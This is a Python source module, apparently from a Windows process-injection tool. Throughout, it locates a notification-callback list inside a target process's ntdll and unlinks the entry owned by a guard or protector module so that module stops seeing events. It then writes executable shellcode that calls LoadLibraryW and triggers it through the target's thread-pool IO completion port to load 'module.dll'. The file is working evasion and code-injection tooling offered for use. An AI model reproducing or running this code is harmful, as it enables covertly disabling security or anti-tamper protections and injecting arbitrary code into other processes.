from __future__ import annotations

import ctypes
import struct
import time
from ctypes import wintypes

from .inject import (
    IS_WINDOWS,
    PAGE_EXECUTE_READWRITE,
    PAGE_READWRITE,
    InjectError,
    _alloc,
    _guard_site,
    _local_stub,
    _log,
    _module_base,
    _modules,
    _owning_module,
    _read_bytes,
    _remote_address,
    _write,
    k32,
)

if IS_WINDOWS:
    ntdll = ctypes.WinDLL("ntdll", use_last_error=True)
else:
    ntdll = None

PROCESS_DUP_HANDLE = 0x0040
DUPLICATE_SAME_ACCESS = 0x0002
SYSTEM_EXTENDED_HANDLE_INFORMATION = 64
STATUS_INFO_LENGTH_MISMATCH = 0xC0000004
STATUS_MASK = 0xFFFFFFFF
OBJECT_TYPE_INFORMATION = 2
STATUS_SUCCESS = 0

NOTIFICATION_CALLBACK = 0x10
NOTIFICATION_CONTEXT = 0x18
NOTIFICATION_ENTRY_SIZE = 0x20

HANDLE_ENTRY = ctypes.sizeof(ctypes.c_void_p) * 3 + 4 + 2 + 2 + 4 + 4


class _UNICODE_STRING(ctypes.Structure):
    _fields_ = [("Length", wintypes.USHORT), ("MaximumLength", wintypes.USHORT),
                ("Buffer", ctypes.c_void_p)]


if IS_WINDOWS:
    ntdll.NtQueryInformationProcess.restype = ctypes.c_long
    ntdll.NtQueryObject.restype = ctypes.c_long
    ntdll.NtQuerySystemInformation.restype = ctypes.c_long
    ntdll.NtSetIoCompletion.restype = ctypes.c_long
    k32.CreateIoCompletionPort.restype = wintypes.HANDLE
    k32.CreateIoCompletionPort.argtypes = [wintypes.HANDLE, wintypes.HANDLE,
                                           ctypes.c_size_t, wintypes.DWORD]
    k32.DuplicateHandle.restype = wintypes.BOOL
    k32.DuplicateHandle.argtypes = [wintypes.HANDLE, wintypes.HANDLE, wintypes.HANDLE,
                                    ctypes.POINTER(wintypes.HANDLE), wintypes.DWORD,
                                    wintypes.BOOL, wintypes.DWORD]


def _u64(handle, address: int) -> int:
    raw = _read_bytes(handle, address, 8)
    return struct.unpack("<Q", raw)[0] if len(raw) == 8 else 0


def _write_u64(handle, address: int, value: int) -> None:
    _write(handle, address, struct.pack("<Q", value))


def _data_region(pid: int, handle: int) -> tuple[int, int] | None:
    import pefile
    from pathlib import Path

    base = _module_base(pid, handle, "ntdll.dll")
    if not base:
        return None
    try:
        image = pefile.PE(str(Path(r"C:\Windows\System32\ntdll.dll")), fast_load=False)
    except Exception:
        return None
    for section in image.sections:
        name = section.Name.rstrip(b"\0").decode("ascii", "replace")
        if name == ".data":
            return base + section.VirtualAddress, section.Misc_VirtualSize
    return None


def _valid_head(handle, head: int) -> bool:
    flink = _u64(handle, head)
    blink = _u64(handle, head + 8)
    if not (0x10000 < flink < 0x7FFFFFFFFFFF) or not (0x10000 < blink < 0x7FFFFFFFFFFF):
        return False
    if flink == head or blink == head:
        return False
    return _u64(handle, flink + 8) == head and _u64(handle, blink) == head


def find_notification_list(pid: int, handle: int, modules) -> int | None:
    region = _data_region(pid, handle)
    if not region:
        return None
    low, size = region
    blob = _read_bytes(handle, low, size)
    if not blob:
        return None
    candidates = []
    for offset in range(0, len(blob) - 16, 8):
        head = low + offset
        flink = struct.unpack_from("<Q", blob, offset)[0]
        blink = struct.unpack_from("<Q", blob, offset + 8)[0]
        if not (0x10000 < flink < 0x7FFFFFFFFFFF) or not (0x10000 < blink < 0x7FFFFFFFFFFF):
            continue
        if flink % 8 or blink % 8 or flink == head or blink == head:
            continue
        candidates.append(head)
    best: tuple[int, int] | None = None
    for head in candidates:
        if not _valid_head(handle, head):
            continue
        entries = walk_notifications(handle, head, modules)
        if not entries:
            continue
        hidden = sum(1 for e in entries if not e["owner"])
        _log(f"candidate list {head:#x}: {len(entries)} entries, {hidden} unlisted")
        score = (hidden, len(entries))
        if best is None or score > best[0]:
            best = (score, head)
    return best[1] if best else None


def _is_executable(handle, address: int) -> bool:
    class MBI(ctypes.Structure):
        _fields_ = [("BaseAddress", ctypes.c_ulonglong), ("AllocationBase", ctypes.c_ulonglong),
                    ("AllocationProtect", wintypes.DWORD), ("__a", wintypes.DWORD),
                    ("RegionSize", ctypes.c_ulonglong), ("State", wintypes.DWORD),
                    ("Protect", wintypes.DWORD), ("Type", wintypes.DWORD), ("__b", wintypes.DWORD)]

    k32.VirtualQueryEx.restype = ctypes.c_size_t
    k32.VirtualQueryEx.argtypes = [wintypes.HANDLE, ctypes.c_void_p, ctypes.POINTER(MBI),
                                   ctypes.c_size_t]
    info = MBI()
    if not k32.VirtualQueryEx(wintypes.HANDLE(handle), ctypes.c_void_p(address),
                              ctypes.byref(info), ctypes.sizeof(info)):
        return False
    return info.State == 0x1000 and bool(info.Protect & (0x10 | 0x20 | 0x40 | 0x80))


def walk_notifications(handle, head: int, modules, limit: int = 64) -> list[dict]:
    entries = []
    node = _u64(handle, head)
    seen = set()
    while node and node != head and node not in seen and len(entries) < limit:
        seen.add(node)
        callback = _u64(handle, node + NOTIFICATION_CALLBACK)
        context = _u64(handle, node + NOTIFICATION_CONTEXT)
        owner = _owning_module(modules, callback) if callback else None
        if not callback or not _is_executable(handle, callback):
            return []
        entries.append({"node": node, "callback": callback, "context": context,
                        "owner": owner})
        node = _u64(handle, node)
    return entries


def protector_module(pid: int, handle: int, modules) -> str | None:
    remote_ntdll = _module_base(pid, handle, "ntdll.dll")
    if not remote_ntdll:
        return None
    for name in ("NtCreateSection", "NtCreateThreadEx"):
        local = _local_stub(name)
        if not local:
            continue
        site = _guard_site(pid, handle, remote_ntdll, local[0])
        if site:
            owner = _owning_module(modules, site)
            if owner:
                return owner
    return None


def hide_notifications(pid: int, handle: int, keep_hidden: bool = True) -> dict:
    modules = _modules(pid, handle)
    head = find_notification_list(pid, handle, modules)
    if not head:
        raise InjectError("the notification list could not be found")
    entries = walk_notifications(handle, head, modules)
    if not entries:
        raise InjectError("the notification list could not be read")

    guard_owner = protector_module(pid, handle, modules)
    _log(f"guard owner: {guard_owner}; entries: "
         + ", ".join(f"{e['owner']}@{e['callback']:#x}" for e in entries))

    chosen = None
    for entry in entries:
        if guard_owner and entry["owner"] == guard_owner:
            chosen = entry
            break
    if chosen is None:
        for entry in entries:
            if not entry["owner"]:
                chosen = entry
                break
    if chosen is None:
        raise InjectError("no notification entry could be hidden")

    node = chosen["node"]
    flink = _u64(handle, node)
    blink = _u64(handle, node + 8)
    _write_u64(handle, blink, flink)
    _write_u64(handle, flink + 8, blink)
    _log(f"hid notification entry {node:#x} ({chosen['owner']})")
    return {"head": head, "node": node, "flink": flink, "blink": blink,
            "owner": chosen["owner"], "keep": keep_hidden}


def restore_notifications(handle, undo: dict) -> None:
    if not undo or undo.get("keep"):
        return
    node, flink, blink = undo["node"], undo["flink"], undo["blink"]
    _write_u64(handle, blink, node)
    _write_u64(handle, flink + 8, node)
    _log(f"restored notification entry {node:#x}")


def _type_name(object_handle) -> str:
    buffer = ctypes.create_string_buffer(0x400)
    needed = wintypes.ULONG()
    status = ntdll.NtQueryObject(wintypes.HANDLE(object_handle), OBJECT_TYPE_INFORMATION,
                                 buffer, ctypes.sizeof(buffer), ctypes.byref(needed))
    if (status & STATUS_MASK) != STATUS_SUCCESS:
        return ""
    text = _UNICODE_STRING.from_buffer(buffer)
    if not text.Buffer or not text.Length:
        return ""
    return ctypes.wstring_at(text.Buffer, text.Length // 2)


def io_completion_type_index() -> int | None:
    port = k32.CreateIoCompletionPort(wintypes.HANDLE(-1), None, 0, 1)
    if not port:
        return None
    try:
        me = k32.GetCurrentProcessId()
        size = 8 << 20
        for _attempt in range(6):
            buffer = ctypes.create_string_buffer(size)
            needed = wintypes.ULONG()
            status = ntdll.NtQuerySystemInformation(
                SYSTEM_EXTENDED_HANDLE_INFORMATION, buffer, size,
                ctypes.byref(needed)) & STATUS_MASK
            if status == STATUS_INFO_LENGTH_MISMATCH:
                size = max(size * 2, needed.value + 0x10000)
                continue
            if status != STATUS_SUCCESS:
                return None
            count = struct.unpack_from("<Q", buffer.raw, 0)[0]
            offset = 16
            raw = buffer.raw
            for _index in range(count):
                entry = raw[offset:offset + HANDLE_ENTRY]
                offset += HANDLE_ENTRY
                if len(entry) < HANDLE_ENTRY:
                    break
                _object, owner, value = struct.unpack_from("<QQQ", entry, 0)
                if owner == me and value == port:
                    return struct.unpack_from("<H", entry, 0x1E)[0]
    finally:
        k32.CloseHandle(port)
    return None


def find_io_completion(pid: int, handle: int) -> int:
    me = k32.GetCurrentProcess()
    size = 8 << 20
    for _attempt in range(6):
        buffer = ctypes.create_string_buffer(size)
        needed = wintypes.ULONG()
        status = ntdll.NtQuerySystemInformation(
            SYSTEM_EXTENDED_HANDLE_INFORMATION, buffer, size, ctypes.byref(needed))
        status &= STATUS_MASK
        if status == STATUS_INFO_LENGTH_MISMATCH:
            size = max(size * 2, needed.value + 0x10000)
            continue
        if status != STATUS_SUCCESS:
            raise InjectError("the client's handles could not be listed")
        count = struct.unpack_from("<Q", buffer.raw, 0)[0]
        wanted = io_completion_type_index()
        offset = 16
        raw = buffer.raw
        for _index in range(count):
            entry = raw[offset:offset + HANDLE_ENTRY]
            offset += HANDLE_ENTRY
            if len(entry) < HANDLE_ENTRY:
                break
            _object, owner, value = struct.unpack_from("<QQQ", entry, 0)
            if owner != pid:
                continue
            if wanted is not None and struct.unpack_from("<H", entry, 0x1E)[0] != wanted:
                continue
            duplicate = wintypes.HANDLE()
            if not k32.DuplicateHandle(wintypes.HANDLE(handle),
                                       wintypes.HANDLE(value),
                                       wintypes.HANDLE(me),
                                       ctypes.byref(duplicate), 0, False,
                                       DUPLICATE_SAME_ACCESS):
                continue
            _log(f"io completion candidate {value:#x} duplicated")
            return duplicate.value
        raise InjectError("no IO completion object found")
    raise InjectError("the client's handles could not be listed")


def loader_stub(pid: int, handle: int) -> int:
    load = _remote_address(pid, handle, "kernel32.dll", "LoadLibraryW")
    region = _alloc(handle, 0x1000, PAGE_EXECUTE_READWRITE)
    code = b"".join([
        b"\x48\x83\xEC\x28",
        b"\x48\x89\xD1",
        b"\x48\xB8", struct.pack("<Q", load),
        b"\xFF\xD0",
        b"\x48\x83\xC4\x28",
        b"\xC3",
    ])
    _write(handle, region, code)
    return region


def start_loader(pid: int, handle: int, dll_path: str, timeout: float = 12.0,
                 wait_for_pipe: bool = True) -> None:
    completion = find_io_completion(pid, handle)
    stub = loader_stub(pid, handle)
    path = _alloc(handle, 0x1000, PAGE_READWRITE)
    try:
        _write(handle, path, dll_path.encode("utf-16-le") + b"\x00\x00")
        direct = _alloc(handle, 0x100, PAGE_READWRITE)
        _write(handle, direct, struct.pack("<QQ", stub, path))
        status = ntdll.NtSetIoCompletion(
            wintypes.HANDLE(completion), ctypes.c_void_p(0),
            ctypes.c_void_p(direct), 0, 0) & STATUS_MASK
        _log(f"NtSetIoCompletion -> {status:#x}")
        if status != STATUS_SUCCESS:
            raise InjectError("the loader could not be queued")
        from .rosemary import pipe_exists

        deadline = time.time() + timeout
        saw_module = False
        while time.time() < deadline:
            if wait_for_pipe and pipe_exists(pid):
                _log("pipe answered after thread-pool start")
                return
            if _module_base(pid, handle, "module.dll"):
                if saw_module and not wait_for_pipe:
                    return
                if not saw_module:
                    saw_module = True
                    _log("module.dll mapped; waiting for its threads")
            time.sleep(0.1)
        if saw_module:
            raise InjectError("the module loaded but did not answer")
        raise InjectError("the loader was queued but the module did not appear")
    finally:
        k32.CloseHandle(completion)
